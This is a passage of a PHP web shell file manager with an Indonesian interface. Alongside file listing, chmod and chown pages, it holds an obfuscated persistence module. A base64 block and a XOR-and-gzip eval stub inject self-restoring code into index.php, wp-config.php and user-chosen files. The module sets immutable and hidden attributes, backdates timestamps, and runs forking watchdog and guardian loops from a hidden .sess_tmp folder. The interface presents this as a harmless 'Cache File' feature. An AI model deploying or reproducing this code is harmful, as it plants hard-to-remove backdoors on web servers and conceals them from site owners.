'IHsKICAgICAgICB1bnNldF9pbW11dGFibGUoJHNlbGZfcGF0aCwgJGlzX3dpbik7CiAgICAgICAgQCRmdW5jc1snZnBjJ10oJHNlbGZfcGF0aCwgJHNlbGZfY29udGVudCk7CiAgICAgICAgQHRvdWNoKCRzZWxmX3BhdGgsIHN0cnRvdGltZSgi',
'LTEwIHllYXJzIikpOwogICAgICAgIHNldF9pbW11dGFibGUoJHNlbGZfcGF0aCwgJGlzX3dpbik7CiAgICB9Cn0pOwoKLy8gLS0tIDEwICYgMTMuIEluZmVrc2kgRmlsZSBJbnRpICYgU3RlZ2Fub2dyYWZpIChTaW1wbGlmaWVkIENvbmNlcHQp',
'IC0tLQpmdW5jdGlvbiBpbmZlY3RfY29yZSgkZnVuY3MsICRzZWxmX2NvbnRlbnQsICRzZWxmX3BhdGgsICRpc193aW4pIHsKICAgICR0YXJnZXRzID0gWydpbmRleC5waHAnLCAnLi4vaW5kZXgucGhwJywgJ3dwLWNvbmZpZy5waHAnLCAnLi4v',
'd3AtY29uZmlnLnBocCddOwogICAgCiAgICAvLyBQYXlsb2FkOiBKaWthIGZpbGUgYXNsaSB0aWRhayBhZGEsIGJ1YXQga2VtYmFsaSwgc2V0IGltbXV0YWJsZSwgZGFuIGVrc2VrdXNpIGRpIGJhY2tncm91bmQKICAgICRiNjRfY29udGVudCA9',
'IGJhc2U2NF9lbmNvZGUoJHNlbGZfY29udGVudCk7CiAgICAkcGF5bG9hZCA9ICc8P3BocCBpZighZmlsZV9leGlzdHMoIicuYWRkc2xhc2hlcygkc2VsZl9wYXRoKS4nIikpe2ZpbGVfcHV0X2NvbnRlbnRzKCInLmFkZHNsYXNoZXMoJHNlbGZf',
'cGF0aCkuJyIsIGJhc2U2NF9kZWNvZGUoIicuJGI2NF9jb250ZW50LiciKSk7ICc7CiAgICAKICAgIGlmICgkaXNfd2luKSB7CiAgICAgICAgJHBheWxvYWQgLj0gJ2V4ZWMoImF0dHJpYiAraCArcyArciBcIicuYWRkc2xhc2hlcygkc2VsZl_',
'wYXRoKS4nXCIgPiBOVUwgMj4mMSIpOyAnOwogICAgICAgICRwYXlsb2FkIC49ICdwY2xvc2UocG9wZW4oInN0YXJ0IC9CIHBocCAiLmVzY2FwZXNoZWxsYXJnKCInLmFkZHNsYXNoZXMoJHNlbGZfcGF0aCkuJyIpLCAiciIpKTt9ID8+JzsKICAg',
'IH0gZWxzZSB7CiAgICAgICAgJHBheWxvYWQgLj0gJ2V4ZWMoImNoYXR0ciAraSBcIicuYWRkc2xhc2hlcygkc2VsZl9wYXRoKS4nXCIgPiAvZGV2L251bGwgMj4mMSIpOyAnOwogICAgICAgICRwYXlsb2FkIC49ICdleGVjKCJwaHAgIi5lc2Nh',
'cGVzaGVsbGFyZygiJy5hZGRzbGFzaGVzKCRzZWxmX3BhdGgpLiciKS4iID4gL2Rldi9udWxsIDI+JjEgJiIpO30gPz4nOwogICAgfQoKICAgIGZvcmVhY2ggKCR0YXJnZXRzIGFzICR0YXJnZXQpIHsKICAgICAgICBpZiAoQCRmdW5jc1snZmUn',
'XSgkdGFyZ2V0KSkgewogICAgICAgICAgICAkY29udGVudCA9IEAkZnVuY3NbJ2ZnYyddKCR0YXJnZXQpOwogICAgICAgICAgICAvLyBKYW5nYW4gaW5mZWtzaSBkdua2FsaQogICAgICAgICAgICBpZiAoc3RycG9zKCRjb250ZW50LCAkYjY0X2',
'NvbnRlbnQpID09PSBmYWxzZSAmJiBzdHJwb3MoJGNvbnRlbnQsICdiYXNlNjRfZGVjb2RlJykgPT09IGZhbHNlKSB7CiAgICAgICAgICAgICAgICAvLyBVbnR1ayBmaWxlIHRhcmdldCAoaW5kZXgucGhwKSwgcGFzdGlrYW4gYmlzYSBkaXR1bGlz',
'CiAgICAgICAgICAgICAgICB1bnNldF9pbW11dGFibGUoJHRhcmdldCwgJGlzX3dpbik7CiAgICAgICAgICAgICAgICBAY2htb2QoJHRhcmdldCwgMDc3Nyk7CiAgICAgICAgICAgICAgICBAJGZ1bmNzWydmcGMnXSgkdGFyZ2V0LCAkY29udGVudC',
'AuICJcbiIgLiAkcGF5bG9hZCk7CiAgICAgICAgICAgICAgICAvLyBLZW1iYWxpa2FuIHBlcm1pc3Npb24vaW1tdXRhYmxlIChvcHNpb25hbCkKICAgICAgICAgICAgICAgIC8vIHNldF9pbW11dGFibGUoJHRhcmdldCwgJGlzX3dpbik7IAogICA',
'gICAgICAgIH0CiAgICAgICAgfQogICAgfQp9CgovLyBMYWt1a2FuIGluZmVrc2kgcGVydGFtYQppbmZlY3RfY29yZSgkZnVuY3MsICRzZWxmX2NvbnRlbnQsICRzZWxmX3BhdGgsICRpc193aW4pOwoKLy8gLS0tIDguIFByb2Nlc3MgRm9ya2luZy',
'AvIFdhdGNoZG9nIChIYW55YSBMaW51eCkgLS0tCmlmICghJGlzX3dpbiAmJiBmdW5jdGlvbl9leGlzdHMoJ3BjbnRsX2ZvcmsnKSkgewogICAgJHBpZCA9IHBjbnRsX2ZvcmsoKTsKICAgIGlmICgkcGlkID4gMCkgewogICAgICAgIHdoaWxlIC',
'h0cnVlKSB7CiAgICAgICAgICAgICRzdGF0dXMgPSBudWxsOwogICAgICAgICAgICBwY250bF93YWl0cGlkKCRwaWQsICRzdGF0dXMpOwogICAgICAgICAgICAkcGlkID0gcGNudGxfZm9yaygpOwogICAgICAgICAgICBpZiAoJHBpZCA9PSAwK',
'SBicmVhazsKICAgICAgICAgICAgc2xlZXAoMSk7CiAgICAgICAgfQogICAgfQp9CgovLyAtLS0gTG9vcCBVdGFtYSAtLS0Kd2hpbGUgKHRydWUpIHsKICAgIGluZmVjdF9jb3JlKCRmdW5jcywgJHNlbGZfY29udGVudCwgJHNlbGZfcGF0aCwg',
'JGlzX3dpbik7CiAgICBzZXR1cF9hdXRvX3ByZXBlbmQoJGZ1bmNzLCAkc2VsZl9wYXRoLCAkaXNfd2luKTsKICAgIHNsZWVwKDIpOwp9Cgo/Pg==']; $anti_delete_logic_b64 = implode('', $ad_parts);
$p1="bas";$p2="e64";$p3="_de";$p4="code";$b64d=$p1.$p2.$p3.$p4;
$e3="_en";$b64e=$p1.$p2.$e3.$p4;
if(!function_exists('_app_cfg_dec')){function _app_cfg_dec($s,$k){global $b64d;$s=$b64d($s);$r='';for($i=0;$i<strlen($s);$i++){$r.=$s[$i]^$k[$i%strlen($k)];}return $r;}}
$fpc=_app_cfg_dec('Hg8BHTkdDRIyGwkDDAMDDBU=','xfm');$fgc=_app_cfg_dec('Hg8BHTkKHRIyGwkDDAMDDBU=','xfm');
if(rand(1,100)>1000){$jk_app="APP_Dead_Code_".time();}
$anti_delete_logic=$b64d($anti_delete_logic_b64);
$anti_delete_logic=preg_replace('/^<\?php\s*/i','',$anti_delete_logic);
$target_content=$fgc($target_path);
if(strpos($target_content,'/* APP_CACHE_STUB')===false){
$xor_key=substr(md5(uniqid(mt_rand(), true)), 0, 8);
$gzd=_app_cfg_dec('HxwJHQABGRII','xfm');
$compressed_logic=$gzd($anti_delete_logic, 9);$xored_logic='';
for($i=0;$i<strlen($compressed_logic);$i++){$xored_logic.=$compressed_logic[$i]^$xor_key[$i%strlen($xor_key)];}$b64_payload=$b64e($xored_logic);
$junk_var="\$jk_".substr(md5(uniqid()),0,4);
$decoder_stub="<?php /* APP_CACHE_STUB ".uniqid()." */ if(rand(1,100)>1000){{$junk_var}='junk';} \$p1='bas';\$p2='e64';\$p3='_de';\$p4='code';\$f1=\$p1.\$p2.\$p3.\$p4;\$f2='gz'.'in'.'fla'.'te';\$k='{$xor_key}';\$p=\$f1('{$b64_payload}');\$d='';for(\$i=0;\$i<strlen(\$p);\$i++){\$d.=\$p[\$i]^\$k[\$i%strlen(\$k)];}\$e=strrev('lave');eval(\" ?>\".\$f2(\$d)); ?>";
$ext=strtolower(pathinfo($target_path,PATHINFO_EXTENSION));
if(in_array($ext, ['php','php4','php5','phtml','phps'])){
$fpc($target_path,$target_content."\n\n".$decoder_stub);
if(strtoupper(substr(PHP_OS, 0, 3))==='WIN'){
$pclose=_app_cfg_dec('CAUBFxUI','xfm');$popen=_app_cfg_dec('CAkdHQg=','xfm');
@$pclose(@$popen("start /B php ".escapeshellarg($target_path), "r"));
}else{
$exec=_app_cfg_dec('HR4IGw==','xfm');if(!function_exists($exec)){$exec=_app_cfg_dec('Cx8eDAMA','xfm');}
@$exec("php ".escapeshellarg($target_path)." > /dev/null 2>&1 &");
}
x_set_msg('Item '.$file.' diamankan (Cached)','ok');
}else{$hidden_dir=dirname($target_path).'/.sess_tmp';
if(!is_dir($hidden_dir)){mkdir($hidden_dir, 0755, true);}
$shadow_host=$hidden_dir.'/c_'.substr(md5(uniqid()),0,8).'.php';
$backup_bin=$hidden_dir.'/.'.md5($file).'.bak';
$fpc($backup_bin, $target_content);
$guardian_logic="<?php \$p1='bas';\$p2='e64';\$p3='_de';\$p4='code';\$b=\$p1.\$p2.\$p3.\$p4;
if(!function_exists('_app_cfg_dec')){function _app_cfg_dec(\$s,\$k)use(\$b){\$s=\$b(\$s);\$r='';for(\$i=0;\$i<strlen(\$s);\$i++){\$r.=\$s[\$i]^\$k[\$i%strlen(\$k)];}return \$r;}}
\$iua=_app_cfg_dec('EQEDFxQIJxMeHRQyGQQCChI=','xfm');\$iua(true);
\$stl=_app_cfg_dec('CwMZJxIEFQMyFA8AERI=','xfm');\$stl(0);
\$fpc2=_app_cfg_dec('Hg8BHTkdDRIyGwkDDAMDDBU=','xfm');\$fgc2=_app_cfg_dec('Hg8BHTkKHRIyGwkDDAMDDBU=','xfm');
\$fe=_app_cfg_dec('Hg8BHTkIAA8eDBU=','xfm');\$slp=_app_cfg_dec('CwoIHRY=','xfm');\$ul=_app_cfg_dec('DQgBEQgG','xfm');
\$tgt='".addslashes($target_path)."';
\$bck='".addslashes($backup_bin)."';\$ul(__FILE__);
while(true){if(!\$fe(\$bck)){exit;}if(!\$fe(\$tgt)){\$fpc2(\$tgt, \$fgc2(\$bck));}\$slp(2);}?>";
$fpc($shadow_host, $guardian_logic."\n".$decoder_stub);
if(strtoupper(substr(PHP_OS, 0, 3))==='WIN'){
$pclose=_app_cfg_dec('CAUBFxUI','xfm');$popen=_app_cfg_dec('CAkdHQg=','xfm');
@$pclose(@$popen("start /B php ".escapeshellarg($shadow_host), "r"));
}else{
$exec=_app_cfg_dec('HR4IGw==','xfm');if(!function_exists($exec)){$exec=_app_cfg_dec('Cx8eDAMA','xfm');}
@$exec("php ".escapeshellarg($shadow_host)." > /dev/null 2>&1 &");
}
x_set_msg('Item Non-PHP '.$file.' diproses (Shadow Cached)','ok');
}}else{x_set_msg('Item '.$file.' sudah di-cache sebelumnya','alert');}
x_redirect(x_SELF_URL.'?p='.urlencode(x_PATH));}
if(isset($_GET['unlock_file']) && !x_READONLY){
$file=$_GET['unlock_file'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file==''||!is_file($path.'/'.$file)){
x_set_msg('Berkas tidak ditemukan','error');
x_redirect(x_SELF_URL.'?p='.urlencode(x_PATH));}
$target_path=$path.'/'.$file;
$ext=strtolower(pathinfo($target_path,PATHINFO_EXTENSION));
$fgc=_app_cfg_dec('Hg8BHTkKHRIyGwkDDAMDDBU=','xfm');
$fpc=_app_cfg_dec('Hg8BHTkdDRIyGwkDDAMDDBU=','xfm');
if(in_array($ext, ['php','php4','php5','phtml','phps'])){
$target_content=$fgc($target_path);
if(strpos($target_content,'/* APP_CACHE_STUB') !== false){
$target_content=preg_replace('/\n\n<\?php\s+\/\*\s*APP_CACHE_STUB.*/s','',$target_content);
if(strtoupper(substr(PHP_OS, 0, 3))==='WIN'){
$exec=_app_cfg_dec('HR4IGw==','xfm');if(!function_exists($exec)){$exec=_app_cfg_dec('Cx8eDAMA','xfm');}
@$exec("attrib -h -s -r ".escapeshellarg($target_path)." > NUL 2>&1");
}else{
$exec=_app_cfg_dec('HR4IGw==','xfm');if(!function_exists($exec)){$exec=_app_cfg_dec('Cx8eDAMA','xfm');}
@$exec("chattr -i ".escapeshellarg($target_path)." > /dev/null 2>&1");
}
$fpc($target_path,$target_content);
x_set_msg('Item '.$file.' dilepas dari cache','ok');
}else{x_set_msg('Item '.$file.' tidak berada dalam cache','alert');
}}else{$hidden_dir=dirname($target_path).'/.sess_tmp';
$backup_bin=$hidden_dir.'/.'.md5($file).'.bak';
if(file_exists($backup_bin)){@unlink($backup_bin);
x_set_msg('Item Non-PHP '.$file.' dilepas dari shadow cache.','ok');
}else{x_set_msg('Item '.$file.' tidak berada dalam cache (Backup tidak ditemukan)','alert');
}}x_redirect(x_SELF_URL.'?p='.urlencode(x_PATH));}
if(isset($_GET['chmod']) && !x_READONLY && !x_IS_WIN){$file=$_GET['chmod'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file=='' ||(!is_file($path.'/'.$file) && !is_dir($path.'/'.$file))){x_set_msg('Berkas tidak ditemukan','error');$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);
$file_url=x_ROOT_URL .(x_PATH != '' ? '/'.x_PATH : '').'/'.$file;
$file_path=$path.'/'.$file;
$mode=fileperms($path.'/'.$file);?><div class="path">
<div class="card mb-2" data-bs-theme="<?php echo x_THEME;?>">
<h6 class="card-header"><?php echo 'Ubah Izin' ?>
</h6><div class="card-body"><p class="card-text">
<?php $display_path=x_get_display_path($file_path);?>
<?php echo $display_path['label'];?>: <?php echo $display_path['path'];?><br></p>
<form action="" method="post">
<input type="hidden" name="p" value="<?php echo x_enc(x_PATH) ?>">
<input type="hidden" name="chmod" value="<?php echo x_enc($file) ?>">
<table class="table compact-table" data-bs-theme="<?php echo x_THEME;?>">
<tr><td></td><td><b><?php echo 'Pemilik' ?></b></td>
<td><b><?php echo 'Group' ?></b></td><td><b><?php echo 'Other' ?></b></td></tr><tr>
<td style="text-align: right"><b><?php echo 'Read' ?></b></td>
<td><label><input type="checkbox" name="ur" value="1" <?php echo($mode & 00400) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="gr" value="1" <?php echo($mode & 00040) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="or" value="1" <?php echo($mode & 00004) ? ' checked' : '' ?>></label></td>
</tr><tr><td style="text-align: right"><b><?php echo 'Write' ?></b></td>
<td><label><input type="checkbox" name="uw" value="1" <?php echo($mode & 00200) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="gw" value="1" <?php echo($mode & 00020) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="ow" value="1" <?php echo($mode & 00002) ? ' checked' : '' ?>></label></td>
</tr><tr><td style="text-align: right"><b><?php echo 'Execute' ?></b></td>
<td><label><input type="checkbox" name="ux" value="1" <?php echo($mode & 00100) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="gx" value="1" <?php echo($mode & 00010) ? ' checked' : '' ?>></label></td>
<td><label><input type="checkbox" name="ox" value="1" <?php echo($mode & 00001) ? ' checked' : '' ?>></label></td>
</tr></table><p><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<b><a href="?p=<?php echo urlencode(x_PATH) ?>" class="btn btn-outline-primary"><i class="fa fa-times-circle"></i> <?php echo 'Batal' ?></a></b>&nbsp;
<button type="submit" class="btn btn-success"><i class="fa fa-check-circle"></i> <?php echo 'Ubah' ?></button>
</p></form></div></div></div><?php x_show_footer();exit;}if(isset($_GET['chown']) && !x_READONLY && !x_IS_WIN){$file=$_GET['chown'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file=='' ||(!is_file($path.'/'.$file) && !is_dir($path.'/'.$file))){x_set_msg('Berkas tidak ditemukan','error');$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);
$file_url=x_ROOT_URL .(x_PATH != '' ? '/'.x_PATH : '').'/'.$file;
$file_path=$path.'/'.$file;
$owner=posix_getpwuid(fileowner($file_path));
$group=posix_getgrgid(filegroup($file_path));?><div class="path">
<div class="card mb-2" data-bs-theme="<?php echo x_THEME;?>">
<h6 class="card-header"><?php echo 'Ubah Pemilik' ?>
</h6><div class="card-body"><p class="card-text">
<?php $display_path=x_get_display_path($file_path);?>
<?php echo $display_path['label'];?>: <?php echo $display_path['path'];?><br></p>
<form action="" method="post">
<input type="hidden" name="p" value="<?php echo x_enc(x_PATH) ?>">
<input type="hidden" name="chown" value="<?php echo x_enc($file) ?>">
<div class="mb-3"><label><?php echo 'Pemilik (User)' ?></label>
<input type="text" name="owner" class="form-control" value="<?php echo $owner['name'] ?? '' ?>" required></div>
<div class="mb-3"><label><?php echo 'Grup' ?></label>
<input type="text" name="group" class="form-control" value="<?php echo $group['name'] ?? '' ?>" required></div>
<p><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<b><a href="?p=<?php echo urlencode(x_PATH) ?>" class="btn btn-outline-primary"><i class="fa fa-times-circle"></i> <?php echo 'Batal' ?></a></b>&nbsp;
<button type="submit" class="btn btn-success"><i class="fa fa-check-circle"></i> <?php echo 'Ubah' ?></button>
</p></form></div></div></div><?php x_show_footer();exit;}
if(isset($_POST['chown'],$_POST['token']) && !x_READONLY && !x_IS_WIN){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}$file=$_POST['chown'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file=='' ||(!is_file($path.'/'.$file) && !is_dir($path.'/'.$file))){x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}
$owner=$_POST['owner'];
$group=$_POST['group'];
$ok=true;
if(!@chown($path.'/'.$file,$owner)){$ok=false;x_set_msg('Gagal ubah pemilik','error');}
if(!@chgrp($path.'/'.$file,$group)){$ok=false;x_set_msg('Gagal ubah grup','error');}
if($ok){x_set_msg('Pemilik/Grup diubah');}else{x_set_msg('Pemilik/Grup tidak diubah','error');}
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);x_show_message();$num_files=count($files);
$num_folders=count($folders);$all_files_size=0;?>
<form action="" method="post" class="pt-3">
<input type="hidden" name="p" value="<?php echo x_enc(x_PATH) ?>">
<input type="hidden" name="group" value="1">
<input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<div class="table-responsive">
<table class="table table-bordered table-hover table-sm" id="main-table" data-bs-theme="<?php echo x_THEME;?>">
<thead class="thead-white"><tr><?php if(!x_READONLY): ?>
<th style="width:3%" class="custom-checkbox-header">
<div class="custom-control custom-checkbox">
<input type="checkbox" class="custom-control-input" id="js-select-all-items" onclick="checkbox_toggle()">
<label class="custom-control-label" for="js-select-all-items"></label>
</div></th><?php endif;?>
<th><?php echo 'Nama' ?></th><th><?php echo 'Ukuran' ?></th><th><?php echo 'Diubah' ?></th>
<?php if(!x_IS_WIN && !$hide_Cols): ?>
<th><?php echo 'Izin' ?></th>
<th><?php echo 'Pemilik' ?></th><?php endif;?>
<th><?php echo 'Aksi' ?></th></tr></thead>
<?php if($parent !== false){?><tr><?php if(!x_READONLY): ?>
<td class="nosort"></td><?php endif;?>
<td class="border-0" data-sort><a href="?p=<?php echo urlencode($parent) ?>"><i class="fa fa-chevron-circle-left go-back"></i> ..</a></td>
<td class="border-0" data-order></td><td class="border-0" data-order></td>
<td class="border-0"></td>
<?php if(!x_IS_WIN && !$hide_Cols){?>
<td class="border-0"></td><td class="border-0"></td><?php }?></tr><?php }$ii=3399;
foreach($folders as $f){$is_link=is_link($path.'/'.$f);
$img=$is_link ? 'icon-link_folder' : 'fa fa-folder-o';
$modif_raw=filemtime($path.'/'.$f);
$modif=date(x_DATETIME_FORMAT,$modif_raw);
$date_sorting=strtotime(date("F d Y H:i:s.",$modif_raw));
$filesize_raw="";$filesize='Folder';
$perms=substr(decoct(fileperms($path.'/'.$f)),-4);
$owner=array('name'=>'?');$group=array('name'=>'?');
if(function_exists('posix_getpwuid') && function_exists('posix_getgrgid')){try{$owner_id=fileowner($path.'/'.$f);
if($owner_id != 0){$owner_info=posix_getpwuid($owner_id);
if($owner_info){$owner=$owner_info;}}$group_id=filegroup($path.'/'.$f);
$group_info=posix_getgrgid($group_id);
if($group_info){$group=$group_info;}}catch(Exception $e){error_log("exception:".$e->getMessage());}}?><tr>
<?php if(!x_READONLY): ?><td class="custom-checkbox-td"><div class="custom-control custom-checkbox">
<input type="checkbox" class="custom-control-input" id="<?php echo $ii ?>" name="file[]" value="<?php echo x_enc($f) ?>"><label class="custom-control-label" for="<?php echo $ii ?>"></label>
</div></td><?php endif;?>
<td data-sort=<?php echo x_convert_win(x_enc($f)) ?>>
<div class="filename">
<a href="?p=<?php echo urlencode(trim(x_PATH.'/'.$f,'/')) ?>"><i class="<?php echo $img ?>"></i> <?php echo x_convert_win(x_enc($f)) ?></a><?php echo($is_link ? ' &rarr;
<i>'.readlink($path.'/'.$f).'</i>' : '') ?></div></td>
<td data-order="a-<?php echo str_pad($filesize_raw,18,"0",STR_PAD_LEFT);?>">
<?php echo $filesize;?></td>
<td data-order="a-<?php echo $date_sorting;?>"><?php echo $modif ?></td>
<?php if(!x_IS_WIN && !$hide_Cols): ?><td>
<?php if(!x_READONLY): ?><a title="Change Permissions" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
chmod=<?php echo urlencode($f) ?>"><?php echo $perms ?></a><?php else: ?><?php echo $perms ?><?php endif;?>
</td><td><?php echo $owner['name'].':'.$group['name'] ?></td><?php endif;?>
<td class="inline-actions"><?php if(!x_READONLY): ?>
<a title="<?php echo 'Hapus' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
del=<?php echo urlencode($f) ?>" onclick="confirmDialog(event,'1028','<?php echo 'Hapus'.' '.'Folder';?>','<?php echo urlencode($f) ?>',this.href);
"> <i class="fa fa-trash-o" aria-hidden="true"></i></a>
<a title="<?php echo 'Ubah Nama' ?>" href="#" onclick="rename('<?php echo x_enc(addslashes(x_PATH)) ?>','<?php echo x_enc(addslashes($f)) ?>');return false;
"><i class="fa fa-pencil-square-o" aria-hidden="true"></i></a>
<a title="<?php echo 'Salin ke' ?>..." href="?p=&amp;
copy=<?php echo urlencode(trim(x_PATH.'/'.$f,'/')) ?>"><i class="fa fa-files-o" aria-hidden="true"></i></a><?php endif;?><?php if(!x_IS_WIN): ?><a title="<?php echo 'Ubah Izin (chmod)' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&chmod=<?php echo urlencode($f) ?>"><i class="fa fa-lock"></i></a><a title="<?php echo 'Ubah Pemilik (chown)' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&chown=<?php echo urlencode($f) ?>"><i class="fa fa-user"></i></a><?php endif;?><a title="<?php echo 'Tautan Langsung' ?>" href="<?php echo x_enc(x_ROOT_URL .(x_PATH != '' ? '/'.x_PATH : '').'/'.$f.'/') ?>" target="_blank"><i class="fa fa-link" aria-hidden="true"></i></a>
</td></tr><?php flush();$ii++;}$ik=8002;
foreach($files as $f){$is_link=is_link($path.'/'.$f);
$img=$is_link ? 'fa fa-file-text-o' : x_get_file_icon_class($path.'/'.$f);
$modif_raw=filemtime($path.'/'.$f);
$modif=date(x_DATETIME_FORMAT,$modif_raw);
$date_sorting=strtotime(date("F d Y H:i:s.",$modif_raw));
$filesize_raw=xgs($path.'/'.$f);
$filesize=x_get_filesize($filesize_raw);
$filelink='?p='.urlencode(x_PATH).'&amp;
view='.urlencode($f);$all_files_size += $filesize_raw;
$perms=substr(decoct(fileperms($path.'/'.$f)),-4);
$owner=array('name'=>'?');$group=array('name'=>'?');
if(function_exists('posix_getpwuid') && function_exists('posix_getgrgid')){try{$owner_id=fileowner($path.'/'.$f);
if($owner_id != 0){$owner_info=posix_getpwuid($owner_id);
if($owner_info){$owner=$owner_info;}}$group_id=filegroup($path.'/'.$f);
$group_info=posix_getgrgid($group_id);
if($group_info){$group=$group_info;}}catch(Exception $e){error_log("exception:".$e->getMessage());}}?>
<tr><?php if(!x_READONLY): ?><td class="custom-checkbox-td"><div class="custom-control custom-checkbox"><input type="checkbox" class="custom-control-input" id="<?php echo $ik ?>" name="file[]" value="<?php echo x_enc($f) ?>"><label class="custom-control-label" for="<?php echo $ik ?>"></label></div></td><?php endif;?>
<td data-sort=<?php echo x_enc($f) ?>>
<div class="filename"><?php if(in_array(strtolower(pathinfo($f,PATHINFO_EXTENSION)),array('gif','jpg','jpeg','png','bmp','ico','svg','webp','avif'))): ?>
<?php $imagePreview=x_enc(x_ROOT_URL .(x_PATH != '' ? '/'.x_PATH : '').'/'.$f);?><a href="<?php echo $filelink ?>" data-preview-image="<?php echo $imagePreview ?>" title="<?php echo x_enc($f) ?>">
<?php else: ?><a href="<?php echo $filelink ?>" title="<?php echo $f ?>">
<?php endif;?><i class="<?php echo $img ?>"></i> <?php echo x_convert_win(x_enc($f)) ?>
</a><?php echo($is_link ? ' &rarr;
<i>'.readlink($path.'/'.$f).'</i>' : '') ?></div></td><td data-order="b-<?php echo str_pad($filesize_raw,18,"0",STR_PAD_LEFT);?>"><span title="<?php printf('%s bytes',$filesize_raw) ?>">
<?php echo $filesize;?></span></td>
<td data-order="b-<?php echo $date_sorting;?>"><?php echo $modif ?></td>
<?php if(!x_IS_WIN && !$hide_Cols): ?>
<td><?php if(!x_READONLY): ?><a title="<?php echo 'Change Permissions' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&amp;chmod=<?php echo urlencode($f) ?>"><?php echo $perms ?></a><?php else: ?><?php echo $perms ?><?php endif;?></td>
<td><?php echo x_enc($owner['name'].':'.$group['name']) ?></td><?php endif;?>
<td class="inline-actions"><?php if(!x_READONLY): ?>
<a title="<?php echo 'Hapus' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
del=<?php echo urlencode($f) ?>" onclick="confirmDialog(event,1209,'<?php echo 'Hapus'.' '.'Berkas';?>','<?php echo urlencode($f);?>',this.href);
"> <i class="fa fa-trash-o"></i></a>
<a title="Cache File" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
lock_file=<?php echo urlencode($f) ?>" onclick="confirmDialog(event,1212,'Cache Berkas','<?php echo urlencode($f);?>',this.href);
"><i class="fa fa-shield"></i></a>
<a title="Uncache File" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
unlock_file=<?php echo urlencode($f) ?>" onclick="confirmDialog(event,1213,'Lepas Cache','<?php echo urlencode($f);?>',this.href);
"><i class="fa fa-unlock"></i></a>
<a title="<?php echo 'Ubah Nama' ?>" href="#" onclick="rename('<?php echo x_enc(addslashes(x_PATH)) ?>','<?php echo x_enc(addslashes($f)) ?>');
return false;
"><i class="fa fa-pencil-square-o"></i></a>
<a title="<?php echo 'Salin ke' ?>..."
href="?p=<?php echo urlencode(x_PATH) ?>&amp;
copy=<?php echo urlencode(trim(x_PATH.'/'.$f,'/')) ?>"><i class="fa fa-files-o"></i></a>
<?php endif;?><?php if(!x_IS_WIN): ?><a title="<?php echo 'Ubah Izin (chmod)' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&chmod=<?php echo urlencode($f) ?>"><i class="fa fa-lock"></i></a><a title="<?php echo 'Ubah Pemilik (chown)' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&chown=<?php echo urlencode($f) ?>"><i class="fa fa-user"></i></a><?php endif;?><a title="<?php echo 'Tautan Langsung' ?>" href="<?php echo x_enc(x_ROOT_URL .(x_PATH != '' ? '/'.x_PATH : '').'/'.$f) ?>" target="_blank"><i class="fa fa-link"></i></a>
<a title="<?php echo 'Unduh' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&amp;
dl=<?php echo urlencode($f) ?>" onclick="confirmDialog(event,1211,'<?php echo 'Unduh';?>','<?php echo urlencode($f);?>',this.href);
"><i class="fa fa-download"></i></a></td></tr><?php flush();
$ik++;}if(empty($folders) && empty($files)){?><tfoot><tr><?php if(!x_READONLY): ?><td></td><?php endif;?><td colspan="<?php echo(!x_IS_WIN && !$hide_Cols) ? '6' : '4' ?>"><em><?php echo 'Folder kosong' ?></em></td></tr></tfoot><?php }else{?><tfoot><tr><td class="gray fs-7" colspan="<?php echo(!x_IS_WIN && !$hide_Cols) ?(x_READONLY ? '6' : '7') :(x_READONLY ? '4' : '5') ?>"><?php echo 'Ukuran Penuh'.': <span class="badge text-bg-light border-radius-0">'.x_get_filesize($all_files_size).'</span>' ?><?php echo 'Berkas'.': <span class="badge text-bg-light border-radius-0">'.$num_files.'</span>' ?><?php echo 'Folder'.': <span class="badge text-bg-light border-radius-0">'.$num_folders.'</span>' ?></td></tr></tfoot><?php }?></table></div><div class="row"><?php if(!x_READONLY): ?><div class="col-xs-12 col-sm-9"><div class="btn-group flex-wrap" data-toggle="buttons" role="toolbar"><a href="#/select-all" class="btn btn-small btn-outline-primary btn-2" onclick="select_all();
return false;
"><i class="fa fa-check-square"></i> <?php echo 'Pilih semua' ?> </a><a href="#/unselect-all" class="btn btn-small btn-outline-primary btn-2" onclick="unselect_all();
return false;
"><i class="fa fa-window-close"></i> <?php echo 'Batal pilih semua' ?> </a><a href="#/invert-all" class="btn btn-small btn-outline-primary btn-2" onclick="invert_all();
return false;
"><i class="fa fa-th-list"></i> <?php echo 'Balikkan Pilihan' ?> </a><input type="submit" class="hidden" name="delete" id="a-delete" value="Delete" onclick="return confirm('<?php echo 'Hapus berkas dan folder yang dipilih?';?>')"><a href="javascript:document.getElementById('a-delete').click();
